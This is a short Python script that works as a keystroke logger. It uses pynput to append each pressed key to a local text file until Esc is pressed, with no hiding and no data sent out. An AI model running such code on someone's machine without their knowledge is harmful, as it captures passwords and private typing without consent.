import pynput.keyboard

def on_press(key):
    # When key is pressed, the keystroke is logged to key_log.txt.
    try:
        with open("key_log.txt", "a") as file:
            file.write(f"Key {key} was pressed\n")

    # When special key is pressed.
    except:
        with open("key_log.txt", "a") as file:
            file.write(f"Special key {key} pressed\n")

def on_release(key):
    # Stops logging when esc key is pressed.
    if key == pynput.keyboard.Key.esc:
        return False

def main():
    with pynput.keyboard.Listener(on_press = on_press, on_release = on_release) as listener:
        listener.join()

if __name__ == "__main__":
    main()
